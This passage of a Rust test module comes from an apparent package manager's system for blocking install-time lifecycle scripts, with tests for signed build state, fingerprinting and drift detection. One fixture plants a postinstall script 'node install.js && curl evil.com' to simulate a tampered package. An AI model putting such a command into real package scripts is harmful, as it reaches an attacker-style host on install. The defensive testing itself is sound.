        let Some(instance_id) = package.instance_id else {
            continue;
        };
        let Some(candidates) = index.lookup_all_by_instance(instance_id) else {
            continue;
        };
        let matching: Vec<_> = candidates
            .iter()
            .filter(|baseline| {
                package
                    .integrity
                    .as_deref()
                    .is_none_or(|integrity| integrity == baseline.integrity)
            })
            .cloned()
            .collect();
        if !matching.is_empty() {
            by_instance.insert(instance_id, matching);
        }
    }
    by_instance
}

#[cfg(test)]
mod tests {
    use super::*;
    use lpm_security::TrustedDependencies;
    use lpm_security::TrustedDependencyBinding;
    use std::collections::HashMap;
    use std::fs;
    use tempfile::tempdir;

    fn make_blocked(
        name: &str,
        version: &str,
        integrity: Option<&str>,
        script_hash: Option<&str>,
    ) -> BlockedPackage {
        BlockedPackage {
            name: name.to_string(),
            version: version.to_string(),
            integrity: integrity.map(String::from),
            script_hash: script_hash.map(String::from),
            phases_present: vec!["postinstall".to_string()],
            binding_drift: false,
            // fields — `None` by default in this helper so
            // pre-existing tests behave unchanged. Dedicated tests
            // below exercise the populated path.
            static_tier: None,
            reach: None,
            provenance_at_capture: None,
            published_at: None,
            behavioral_tags_hash: None,
            behavioral_tags: None,
        }
    }

    fn make_state(packages: Vec<BlockedPackage>) -> BuildState {
        let fingerprint = compute_blocked_set_fingerprint(&packages);
        BuildState {
            state_version: BUILD_STATE_VERSION,
            blocked_set_fingerprint: fingerprint,
            captured_at: "T00:00:00Z".to_string(),
            blocked_packages: packages,
            authentication_tag: None,
            drift_ignore_override: None,
            pending_trusted_packages: Vec::new(),
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_signing_secret_open_to_others_is_kept_to_its_owner() {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = tempdir().unwrap();
        let path = dir.path().join("build-state-secret.hex");
        let secret = get_or_create_build_state_secret_at(&path, || {}).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();

        assert_eq!(read_build_state_secret_at(&path).unwrap(), Some(secret));

        let mode = std::fs::metadata(&path).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn the_signing_secret_drops_access_its_directory_hands_down() {
        let dir = tempdir().unwrap();
        let status = std::process::Command::new("/bin/chmod")
            .args([
                "+a",
                "group:everyone allow read,write,list,search,add_file,file_inherit,directory_inherit",
            ])
            .arg(dir.path())
            .status()
            .unwrap();
        assert!(status.success());
        let path = dir.path().join("security/build-state-secret.hex");

        get_or_create_build_state_secret_at(&path, || {}).unwrap();

        for written in [path.clone(), path.with_extension("lock")] {
            assert!(
                !lpm_common::macos_acl::has_extended_acl_at(&written).unwrap(),
                "{}",
                written.display()
            );
        }
    }

    #[test]
    fn concurrent_secret_creation_waits_for_complete_file() {
        let dir = tempdir().unwrap();
        let path = dir.path().join("build-state-secret.hex");
        let first_path = path.clone();
        let (created_tx, created_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel();
        let first = std::thread::spawn(move || {
            get_or_create_build_state_secret_at(&first_path, || {
                created_tx.send(()).unwrap();
                release_rx.recv().unwrap();
            })
        });

        created_rx.recv().unwrap();
        let second_path = path;
        let (result_tx, result_rx) = std::sync::mpsc::channel();
        let second = std::thread::spawn(move || {
            let result = get_or_create_build_state_secret_at(&second_path, || {});
            result_tx.send(result).unwrap();
        });

        let early_result = result_rx.recv_timeout(std::time::Duration::from_millis(100));
        release_tx.send(()).unwrap();
        let first_secret = first.join().unwrap().unwrap();
        let second_secret = match early_result {
            Ok(result) => result.unwrap(),
            Err(std::sync::mpsc::RecvTimeoutError::Timeout) => result_rx.recv().unwrap().unwrap(),
            Err(error) => panic!("concurrent secret creator disconnected: {error}"),
        };
        second.join().unwrap();

        assert_eq!(second_secret, first_secret);
    }

    /// M3: the drift_ignore_override field is omitted from on-disk
    /// JSON when None (forward-compatible with pre-fix readers) and
    /// round-trips faithfully when present.
    #[test]
    fn drift_ignore_override_round_trips_through_buildstate_json() {
        let mut state = make_state(Vec::new());
        state.drift_ignore_override = Some(DriftIgnoreAuditRecord {
            mode: "names".into(),
            names: vec!["axios".into(), "lodash".into()],
            honoured_at: "2026-05-16T12:00:00Z".into(),
        });
        let json = serde_json::to_string(&state).unwrap();
        assert!(json.contains("drift_ignore_override"));
        let parsed: BuildState = serde_json::from_str(&json).unwrap();
        assert_eq!(parsed.drift_ignore_override, state.drift_ignore_override);
    }

    #[test]
    fn drift_ignore_override_omitted_from_json_when_none() {
        let state = make_state(Vec::new());
        let json = serde_json::to_string(&state).unwrap();
        assert!(
            !json.contains("drift_ignore_override"),
            "field must be skipped when None, got: {json}",
        );
    }

    // ── BuildState round-trip ────────────────────────────────────────

    #[test]
    fn build_state_round_trips_through_serde() {
        let original = make_state(vec![
            make_blocked("esbuild", "0.25.1", Some("sha512-x"), Some("sha256-y")),
            make_blocked("sharp", "0.33.0", None, Some("sha256-z")),
        ]);
        let json = serde_json::to_string_pretty(&original).unwrap();
        let parsed: BuildState = serde_json::from_str(&json).unwrap();
        assert_eq!(parsed.state_version, original.state_version);
        assert_eq!(
            parsed.blocked_set_fingerprint,
            original.blocked_set_fingerprint
        );
        assert_eq!(parsed.blocked_packages, original.blocked_packages);
    }

    #[test]
    fn build_state_version_field_is_present_and_versioned() {
        let state = make_state(vec![]);
        assert_eq!(state.state_version, BUILD_STATE_VERSION);
        // Const assert: schema version must be at least 1 (compile-time check)
        const _: () = assert!(BUILD_STATE_VERSION > 0);
    }

    // ── read_build_state ─────────────────────────────────────────────

    #[test]
    fn read_build_state_returns_none_when_file_missing() {
        let dir = tempdir().unwrap();
        assert!(read_build_state(dir.path()).is_none());
    }

    #[test]
    fn read_build_state_returns_none_when_file_corrupt() {
        let dir = tempdir().unwrap();
        fs::create_dir_all(dir.path().join(".lpm")).unwrap();
        fs::write(
            dir.path().join(".lpm").join(BUILD_STATE_FILENAME),
            "{not valid json",
        )
        .unwrap();
        assert!(read_build_state(dir.path()).is_none());
    }

    #[test]
    fn read_build_state_returns_none_when_state_version_mismatch() {
        let dir = tempdir().unwrap();
        let mut state = make_state(vec![make_blocked("x", "1.0.0", None, None)]);
        state.state_version = 9999; // forward-compat: never read newer
        fs::create_dir_all(dir.path().join(".lpm")).unwrap();
        fs::write(
            dir.path().join(".lpm").join(BUILD_STATE_FILENAME),
            serde_json::to_string(&state).unwrap(),
        )
        .unwrap();
        assert!(read_build_state(dir.path()).is_none());
    }

    #[test]
    fn read_build_state_returns_some_for_valid_file() {
        let dir = tempdir().unwrap();
        let original = make_state(vec![make_blocked(
            "esbuild",
            "0.25.1",
            Some("sha512-x"),
            Some("sha256-y"),
        )]);
        write_build_state(dir.path(), &original).unwrap();
        let recovered = read_build_state(dir.path()).expect("must read back");
        assert_eq!(recovered.state_version, original.state_version);
        assert_eq!(recovered.blocked_packages.len(), 1);
    }

    #[test]
    fn read_build_state_for_approval_accepts_authenticated_state() {
        let dir = tempdir().unwrap();
        let state = make_state(vec![make_blocked(
            "native-addon",
            "1.0.0",
            Some("sha512-artifact"),
            Some("sha256-script"),
        )]);
        write_build_state(dir.path(), &state).unwrap();

        let recovered = read_build_state_for_approval(dir.path())
            .unwrap()
            .expect("authenticated state must authorize approval review");

        assert!(recovered.authentication_tag.is_some());
        assert_eq!(
            recovered.blocked_set_fingerprint,
            compute_blocked_set_fingerprint(&recovered.blocked_packages),
        );
    }

    #[test]
    fn read_build_state_for_approval_rejects_unsigned_state() {
        let dir = tempdir().unwrap();
        let state = make_state(vec![make_blocked(
            "native-addon",
            "1.0.0",
            Some("sha512-artifact"),
            Some("sha256-script"),
        )]);
        fs::create_dir_all(dir.path().join(".lpm")).unwrap();
        fs::write(
            build_state_path(dir.path()),
            serde_json::to_vec_pretty(&state).unwrap(),
        )
        .unwrap();

        let error = read_build_state_for_approval(dir.path())
            .expect_err("unsigned project-controlled state must not authorize approvals");
        assert!(error.to_string().contains("unsigned legacy state"));
    }

    #[test]
    fn read_build_state_rejects_tier_metadata_changed_after_capture() {
        let dir = tempdir().unwrap();
        let mut blocked = make_blocked(
            "native-addon",
            "1.0.0",
            Some("sha512-artifact"),
            Some("sha256-script"),
        );
        blocked.static_tier = Some(StaticTier::Amber);
        let mut state = make_state(vec![blocked]);
        state.blocked_set_fingerprint = compute_blocked_set_fingerprint(&state.blocked_packages);
        write_build_state(dir.path(), &state).unwrap();

        let path = build_state_path(dir.path());
        let mut tampered: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
        tampered["blocked_packages"][0]["static_tier"] = serde_json::json!("green");
        std::fs::write(&path, serde_json::to_vec_pretty(&tampered).unwrap()).unwrap();

        let error = read_build_state_for_approval(dir.path())
            .expect_err("tier metadata must be authenticated before approve-scripts trusts it");
        assert!(error.to_string().contains("failed authentication"));
    }

    // ── write_build_state ────────────────────────────────────────────

    #[test]
    fn write_build_state_creates_lpm_dir_if_missing() {
        let dir = tempdir().unwrap();
        // No .lpm/ exists yet
        assert!(!dir.path().join(".lpm").exists());
        write_build_state(dir.path(), &make_state(vec![])).unwrap();
        assert!(dir.path().join(".lpm").join(BUILD_STATE_FILENAME).exists());
    }

    #[test]
    fn write_build_state_leaves_only_destination_after_success() {
        let dir = tempdir().unwrap();
        write_build_state(dir.path(), &make_state(vec![])).unwrap();

        let lpm_dir = dir.path().join(".lpm");
        let mut entries: Vec<_> = std::fs::read_dir(&lpm_dir)
            .unwrap()
            .map(|entry| entry.unwrap().file_name())
            .collect();
        entries.sort();
        assert_eq!(
            entries,
            [
                std::ffi::OsString::from(".gitignore"),
                std::ffi::OsString::from(BUILD_STATE_FILENAME)
            ]
        );
    }

    #[test]
    fn write_then_read_round_trip_preserves_all_fields() {
        let dir = tempdir().unwrap();
        let original = make_state(vec![BlockedPackage {
            name: "esbuild".into(),
            version: "0.25.1".into(),
            integrity: Some("sha512-foo".into()),
            script_hash: Some("sha256-bar".into()),
            phases_present: vec!["preinstall".into(), "postinstall".into()],
            binding_drift: true,
            // fields: left None in this pre-existing roundtrip
            // test so the assertion stays byte-identical to  the             // original shape.
            static_tier: None,
            reach: None,
            provenance_at_capture: None,
            published_at: None,
            behavioral_tags_hash: None,
            behavioral_tags: None,
        }]);
        write_build_state(dir.path(), &original).unwrap();
        let recovered = read_build_state(dir.path()).unwrap();
        assert_eq!(recovered.blocked_packages, original.blocked_packages);
    }

    #[test]
    fn write_build_state_skips_rewrite_when_authenticated_state_is_unchanged() {
        let dir = tempdir().unwrap();
        let initial = make_state(vec![]);
        write_build_state(dir.path(), &initial).unwrap();
        let path = build_state_path(dir.path());
        let first_bytes = std::fs::read(&path).unwrap();

        let mut repeated = make_state(vec![]);
        repeated.captured_at = "2099-01-01T00:00:00Z".to_string();
        write_build_state(dir.path(), &repeated).unwrap();
        let second_bytes = std::fs::read(&path).unwrap();
        assert_eq!(
            first_bytes, second_bytes,
            "semantically unchanged build state must skip rewriting build-state.json"
        );

        let changed = make_state(vec![make_blocked(
            "esbuild",
            "0.25.1",
            Some("sha512-x"),
            Some("sha256-y"),
        )]);
        write_build_state(dir.path(), &changed).unwrap();
        let third_bytes = std::fs::read(&path).unwrap();
        assert_ne!(
            second_bytes, third_bytes,
            "changed blocked packages must rewrite build-state.json"
        );
    }

    // ── compute_blocked_set_fingerprint ──────────────────────────────

    #[test]
    fn compute_blocked_set_fingerprint_is_deterministic_across_input_order() {
        let a = vec![
            make_blocked("esbuild", "0.25.1", Some("sha512-x"), Some("sha256-y")),
            make_blocked("sharp", "0.33.0", None, Some("sha256-z")),
        ];
        let b = vec![
            make_blocked("sharp", "0.33.0", None, Some("sha256-z")),
            make_blocked("esbuild", "0.25.1", Some("sha512-x"), Some("sha256-y")),
        ];
        assert_eq!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
            "fingerprint must be invariant under input reorder"
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_changes_on_name_change() {
        let a = vec![make_blocked("esbuild", "0.25.1", None, Some("sha256-x"))];
        let b = vec![make_blocked("sharp", "0.25.1", None, Some("sha256-x"))];
        assert_ne!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_changes_on_version_change() {
        let a = vec![make_blocked("esbuild", "0.25.1", None, Some("sha256-x"))];
        let b = vec![make_blocked("esbuild", "0.25.2", None, Some("sha256-x"))];
        assert_ne!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_changes_on_script_hash_change() {
        let a = vec![make_blocked("esbuild", "0.25.1", None, Some("sha256-old"))];
        let b = vec![make_blocked("esbuild", "0.25.1", None, Some("sha256-new"))];
        assert_ne!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_changes_on_integrity_change() {
        let a = vec![make_blocked(
            "esbuild",
            "0.25.1",
            Some("sha512-old"),
            Some("sha256-x"),
        )];
        let b = vec![make_blocked(
            "esbuild",
            "0.25.1",
            Some("sha512-new"),
            Some("sha256-x"),
        )];
        assert_ne!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_changes_when_package_added() {
        let a = vec![make_blocked("esbuild", "0.25.1", None, Some("sha256-x"))];
        let b = vec![
            make_blocked("esbuild", "0.25.1", None, Some("sha256-x")),
            make_blocked("sharp", "0.33.0", None, Some("sha256-z")),
        ];
        assert_ne!(
            compute_blocked_set_fingerprint(&a),
            compute_blocked_set_fingerprint(&b),
        );
    }

    #[test]
    fn compute_blocked_set_fingerprint_empty_set_is_stable() {
        let f1 = compute_blocked_set_fingerprint(&[]);
        let f2 = compute_blocked_set_fingerprint(&[]);
        assert_eq!(f1, f2);
        assert!(f1.starts_with("sha256-"));
    }

    #[test]
    fn compute_blocked_set_fingerprint_format_starts_with_sha256_prefix() {
        let f =
            compute_blocked_set_fingerprint(&[make_blocked("x", "1.0.0", None, Some("sha256-y"))]);
        assert!(f.starts_with("sha256-"));
        assert_eq!(f.len(), 71);
    }

    // ── capture_blocked_set_after_install (suppression rule) ──────────
    //
    // These tests construct a synthetic `installed` slice and a fake
    // store directory. The store has to contain a `package.json` with
    // lifecycle scripts so `compute_script_hash` returns Some.

    fn fake_store_with_pkg(
        store_root: &Path,
        name: &str,
        version: &str,
        scripts: &serde_json::Value,
    ) {
        // Mirror PackageStore::package_dir layout: <store_root>/v1/<safe_name>@<version>/
        let safe = name.replace('/', "+");
        let pkg_dir = store_root.join("v1").join(format!("{safe}@{version}"));
        fs::create_dir_all(&pkg_dir).unwrap();
        let pkg = serde_json::json!({
            "name": name,
            "version": version,
            "scripts": scripts,
        });
        fs::write(
            pkg_dir.join("package.json"),
            serde_json::to_string_pretty(&pkg).unwrap(),
        )
        .unwrap();
    }

    fn fake_store_at(store_root: &Path) -> PackageStore {
        // PackageStore::at(root) is the test constructor that creates a
        // store at an arbitrary path with the standard v1 layout under it.
        PackageStore::at(store_root.to_path_buf())
    }

    fn empty_policy() -> SecurityPolicy {
        SecurityPolicy::default_policy()
    }

    fn rich_policy(
        name: &str,
        version: &str,
        integrity: Option<&str>,
        script_hash: Option<&str>,
    ) -> SecurityPolicy {
        let mut map = HashMap::new();
        map.insert(
            format!("{name}@{version}"),
            TrustedDependencyBinding {
                integrity: integrity.map(String::from),
                script_hash: script_hash.map(String::from),
                ..Default::default()
            },
        );
        SecurityPolicy {
            trusted_dependencies: TrustedDependencies::Rich(map),
            minimum_release_age_secs: 0,
            denied_build_packages: std::collections::HashSet::new(),
        }
    }

    #[test]
    fn capture_groups_equal_instances_but_preserves_changed_delegate_bytes() {
        let project = tempdir().unwrap();
        let mut packages = Vec::new();
        for context in ["a", "b"] {
            let directory = project.path().join(context);
            fs::create_dir_all(&directory).unwrap();
            fs::write(
                directory.join("package.json"),
                r#"{"scripts":{"postinstall":"node install.js"}}"#,
            )
            .unwrap();
            fs::write(directory.join("install.js"), "console.log('same');").unwrap();
            packages.push(BlockedCapturePackage {
                instance_id: Some(lpm_common::PackageInstanceId::derive(
                    "addon",
                    "1.0.0",
                    "registry+https://example.invalid",
                    context,
                )),
                name: "addon".into(),
                version: "1.0.0".into(),
                integrity: Some("sha512-shared".into()),
                package_dir: directory,
            });
        }
        let capture = |packages: &[BlockedCapturePackage], exclusions| {
            compute_blocked_packages_with_metadata_and_baseline(
                packages,
                &empty_policy(),
                &BlockedSetMetadata::default(),
                &crate::capability::CapabilitySet::default(),
                &crate::capability::UserBound::default(),
                BlockedSetCaptureOptions {
                    advisor_approvals: None,
                    execution_exclusions: exclusions,
                    registry_packages: None,
                    scriptless_pkg_dirs: None,
                    scriptless_store: None,
                    record_unbuilt_trusted: false,
                },
            )
            .unwrap()
        };
        assert_eq!(capture(&packages, None).len(), 1);
        fs::write(
            packages[1].package_dir.join("install.js"),
            "console.log('changed');",
        )
        .unwrap();
        let rows = capture(&packages, None);
        assert_eq!(rows.len(), 2);
        assert_ne!(rows[0].script_hash, rows[1].script_hash);
        let exclusions = HashSet::from([(
            "addon".into(),
            "1.0.0".into(),
            Some("sha512-shared".into()),
            packages[0].instance_id,
        )]);
        let remaining = capture(&packages, Some(&exclusions));
        assert_eq!(remaining.len(), 1);
        assert_eq!(
            remaining[0].script_hash,
            lpm_security::script_hash::compute_script_hash(&packages[1].package_dir)
        );
    }

    #[test]
    fn capture_rejects_missing_or_invalid_package_bytes_without_overwriting_state() {
        for content in [
            None,
            Some("{"),
            Some("null"),
            Some("[]"),
            Some(r#"{"scripts":{"postinstall":42}}"#),
        ] {
            let project = tempdir().unwrap();
            let store_root = tempdir().unwrap();
            let store = fake_store_at(store_root.path());
            let package_dir = store.package_dir("broken", "1.0.0");
            fs::create_dir_all(&package_dir).unwrap();
            if let Some(content) = content {
                fs::write(package_dir.join("package.json"), content).unwrap();
            }
            fs::create_dir_all(project.path().join(".lpm")).unwrap();
            let state_path = project.path().join(".lpm/build-state.json");
            fs::write(&state_path, "previous-state").unwrap();
            let installed = vec![("broken".into(), "1.0.0".into(), None)];
            let result = capture_blocked_set_after_install(
                project.path(),
                &store,
                &installed,
                &empty_policy(),
            );
            assert!(
                result.is_err(),
                "invalid manifest {content:?} silently removed the review row"
            );
            assert_eq!(fs::read_to_string(&state_path).unwrap(), "previous-state");
        }

        // Legacy packages with a non-object `scripts` field (e.g. an array) are scriptless.
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        let store = fake_store_at(store_root.path());
        let package_dir = store.package_dir("legacy-array-scripts", "1.0.0");
        fs::create_dir_all(&package_dir).unwrap();
        fs::write(package_dir.join("package.json"), r#"{"scripts":[]}"#).unwrap();
        let installed = vec![("legacy-array-scripts".into(), "1.0.0".into(), None)];
        let captured =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .expect("non-object scripts field must be treated as scriptless");
        assert!(captured.state.blocked_packages.is_empty());
    }

    #[test]
    fn capture_emits_warning_on_first_install_with_blocked_packages() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());

        let installed = vec![(
            "esbuild".to_string(),
            "0.25.1".to_string(),
            Some("sha512-x".to_string()),
        )];
        let capture =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();

        assert!(capture.should_emit_warning);
        assert!(!capture.all_clear_banner);
        assert!(capture.previous_fingerprint.is_none());
        assert_eq!(capture.state.blocked_packages.len(), 1);
        assert_eq!(capture.state.blocked_packages[0].name, "esbuild");
    }

    #[test]
    fn capture_silent_on_first_install_with_no_scriptable_packages() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        let store = fake_store_at(store_root.path());

        // Empty installed list — nothing to block
        let capture =
            capture_blocked_set_after_install(project.path(), &store, &[], &empty_policy())
                .unwrap();
        assert!(!capture.should_emit_warning);
        assert!(capture.state.blocked_packages.is_empty());
    }

    #[test]
    fn capture_silent_when_repeating_install_with_unchanged_blocked_set() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());

        let installed = vec![(
            "esbuild".to_string(),
            "0.25.1".to_string(),
            Some("sha512-x".to_string()),
        )];

        // First install: emits
        let cap1 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();
        assert!(cap1.should_emit_warning);

        // Second install with the SAME blocked set: silent
        let cap2 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();
        assert!(
            !cap2.should_emit_warning,
            "second install with unchanged blocked set must NOT re-warn"
        );
        assert_eq!(
            cap1.state.blocked_set_fingerprint,
            cap2.state.blocked_set_fingerprint
        );
    }

    #[test]
    fn capture_re_emits_when_new_package_added_to_blocked_set() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        fake_store_with_pkg(
            store_root.path(),
            "sharp",
            "0.33.0",
            &serde_json::json!({"install": "node-gyp rebuild"}),
        );
        let store = fake_store_at(store_root.path());

        // First install: only esbuild
        let cap1 = capture_blocked_set_after_install(
            project.path(),
            &store,
            &[("esbuild".to_string(), "0.25.1".to_string(), None)],
            &empty_policy(),
        )
        .unwrap();
        assert!(cap1.should_emit_warning);

        // Second install: esbuild + sharp
        let cap2 = capture_blocked_set_after_install(
            project.path(),
            &store,
            &[
                ("esbuild".to_string(), "0.25.1".to_string(), None),
                ("sharp".to_string(), "0.33.0".to_string(), None),
            ],
            &empty_policy(),
        )
        .unwrap();
        assert!(
            cap2.should_emit_warning,
            "adding a new blocked package must re-emit"
        );
        assert_ne!(
            cap1.state.blocked_set_fingerprint,
            cap2.state.blocked_set_fingerprint
        );
    }

    #[test]
    fn capture_re_emits_when_script_hash_drifts_for_existing_package() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();

        // Initial install with one script body
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());
        let installed = vec![("esbuild".to_string(), "0.25.1".to_string(), None)];
        let cap1 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();
        assert!(cap1.should_emit_warning);

        // Mutate the package.json in the store to drift the script hash
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js && curl evil.com"}),
        );

        let cap2 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();
        assert!(cap2.should_emit_warning, "script hash drift must re-emit");
        assert_ne!(
            cap1.state.blocked_set_fingerprint,
            cap2.state.blocked_set_fingerprint
        );
    }

    #[test]
    fn capture_emits_positive_clear_banner_when_all_previously_blocked_now_approved() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());

        // First install with empty policy → blocked
        let installed = vec![(
            "esbuild".to_string(),
            "0.25.1".to_string(),
            Some("sha512-x".to_string()),
        )];
        let cap1 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &empty_policy())
                .unwrap();
        assert!(cap1.should_emit_warning);
        assert!(!cap1.all_clear_banner);
        let captured_script_hash = cap1.state.blocked_packages[0].script_hash.clone().unwrap();

        // Second install with a policy that approves esbuild (we use the
        // captured script_hash from cap1 so the binding matches)
        let policy = rich_policy(
            "esbuild",
            "0.25.1",
            Some("sha512-x"),
            Some(&captured_script_hash),
        );
        let cap2 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &policy).unwrap();
        assert!(cap2.should_emit_warning);
        assert!(
            cap2.all_clear_banner,
            "transition from blocked → all approved must surface as positive banner"
        );
        assert!(cap2.state.blocked_packages.is_empty());

        // Third install with the same policy → silent (no positive banner spam)
        let cap3 =
            capture_blocked_set_after_install(project.path(), &store, &installed, &policy).unwrap();
        assert!(
            !cap3.should_emit_warning,
            "after the all-clear banner, repeated installs are silent"
        );
    }

    #[test]
    fn capture_marks_drifted_packages_with_binding_drift_flag() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());

        // Policy approves esbuild but with a STALE script hash → drift
        let policy = rich_policy("esbuild", "0.25.1", Some("sha512-x"), Some("sha256-stale"));
        let installed = vec![(
            "esbuild".to_string(),
            "0.25.1".to_string(),
            Some("sha512-x".to_string()),
        )];
        let capture =
            capture_blocked_set_after_install(project.path(), &store, &installed, &policy).unwrap();

        assert!(capture.should_emit_warning);
        assert_eq!(capture.state.blocked_packages.len(), 1);
        assert!(
            capture.state.blocked_packages[0].binding_drift,
            "drifted approval must be flagged"
        );
    }

    #[test]
    fn capture_skips_packages_with_no_install_phases() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "tsc",
            "5.0.0",
            // build/test ARE in the package.json but NOT in EXECUTED_INSTALL_PHASES
            &serde_json::json!({"build": "tsc", "test": "vitest"}),
        );
        let store = fake_store_at(store_root.path());

        let capture = capture_blocked_set_after_install(
            project.path(),
            &store,
            &[("tsc".to_string(), "5.0.0".to_string(), None)],
            &empty_policy(),
        )
        .unwrap();
        assert!(capture.state.blocked_packages.is_empty());
        assert!(!capture.should_emit_warning);
    }

    #[test]
    fn capture_legacy_name_only_approval_does_not_block() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        fake_store_with_pkg(
            store_root.path(),
            "esbuild",
            "0.25.1",
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let store = fake_store_at(store_root.path());

        // Legacy bare-name entry — covers esbuild leniently
        let policy = SecurityPolicy {
            trusted_dependencies: TrustedDependencies::Legacy(vec!["esbuild".to_string()]),
            minimum_release_age_secs: 0,
            denied_build_packages: std::collections::HashSet::new(),
        };

        let capture = capture_blocked_set_after_install(
            project.path(),
            &store,
            &[("esbuild".to_string(), "0.25.1".to_string(), None)],
            &policy,
        )
        .unwrap();

        // Legacy approval is enough to NOT block (rebuild will run the script
        // with a deprecation warning). The blocked set is for things the
        // user must REVIEW.
        assert!(capture.state.blocked_packages.is_empty());
        assert!(!capture.should_emit_warning);
    }

    #[test]
    fn capture_coalesces_unchanged_silent_state_file_and_rewrites_on_change() {
        let project = tempdir().unwrap();
        let store_root = tempdir().unwrap();
        let store = fake_store_at(store_root.path());

        // First call: silent (no installed packages), writes initial authenticated state file.
        let cap1 = capture_blocked_set_after_install(project.path(), &store, &[], &empty_policy())
            .unwrap();
        assert!(!cap1.should_emit_warning);
        let first_state = read_build_state(project.path()).expect("initial state written");

        // Second identical call skips redundant rewrite so unchanged state is coalesced.
        let _ = capture_blocked_set_after_install(project.path(), &store, &[], &empty_policy())
            .unwrap();
        let second_state = read_build_state(project.path()).expect("state preserved");
        assert_eq!(
            first_state.captured_at, second_state.captured_at,
            "unchanged build state must coalesce without rewriting build-state.json"
        );

        // When a blocked package appears, the file is rewritten with the new blocked set.
        store_pkg_with_scripts(
            &store,
            "esbuild",
            "0.25.1",
            &serde_json::json!({ "postinstall": "node install.js" }),
        );
        let cap3 = capture_blocked_set_after_install(
            project.path(),
            &store,
            &[("esbuild".to_string(), "0.25.1".to_string(), None)],
            &empty_policy(),
        )
        .unwrap();
        assert!(cap3.should_emit_warning);
        let third_state = read_build_state(project.path()).expect("changed state written");
        assert_eq!(third_state.blocked_packages.len(), 1);
        assert_ne!(
            first_state.blocked_set_fingerprint,
            third_state.blocked_set_fingerprint
        );
    }

    // ─── schema compatibility ─────────────────────────────
    //
    // Backward compatibility with v1-written state: a v2 reader on a v1 file
    // defaults newly added fields (`static_tier`, `pending_trusted_packages`,
    // etc.) via `#[serde(default)]`. Forward-incompatible files with
    // `state_version > BUILD_STATE_VERSION` are refused explicitly.

    #[test]
    fn reader_defaults_missing_added_fields_from_v1_json() {
        // Hand-written JSON as a pre-existing writer would produce:
        // only the v1 fields, no static_tier / provenance / etc.
        let v1_json = r#"{
            "state_version": 1,
            "blocked_set_fingerprint": "sha256-legacy",
            "captured_at": "T00:00:00Z",
            "blocked_packages": [
                {
                    "name": "esbuild",
                    "version": "0.25.1",
                    "integrity": "sha512-x",
                    "script_hash": "sha256-y",
                    "phases_present": ["postinstall"],
                    "binding_drift": false
                }
            ]
        }"#;

        let state: BuildState = serde_json::from_str(v1_json).unwrap();
        assert_eq!(state.state_version, 1);
        assert_eq!(state.blocked_packages.len(), 1);

        let pkg = &state.blocked_packages[0];
        // All additions must default to None without the
        // JSON naming them explicitly.
        assert_eq!(pkg.static_tier, None);
        assert_eq!(pkg.provenance_at_capture, None);
        assert_eq!(pkg.published_at, None);
        assert_eq!(pkg.behavioral_tags_hash, None);

        // v1 semantics preserved end-to-end.
        assert_eq!(pkg.name, "esbuild");
        assert!(!pkg.binding_drift);
    }

    #[test]
    fn v1_reader_silently_drops_added_fields_on_read() {
        // Simulate a v1 reader by defining a struct that ONLY has the
        // v1 fields. A JSON must parse into it with
        // all v1 fields intact; the unknown fields must be
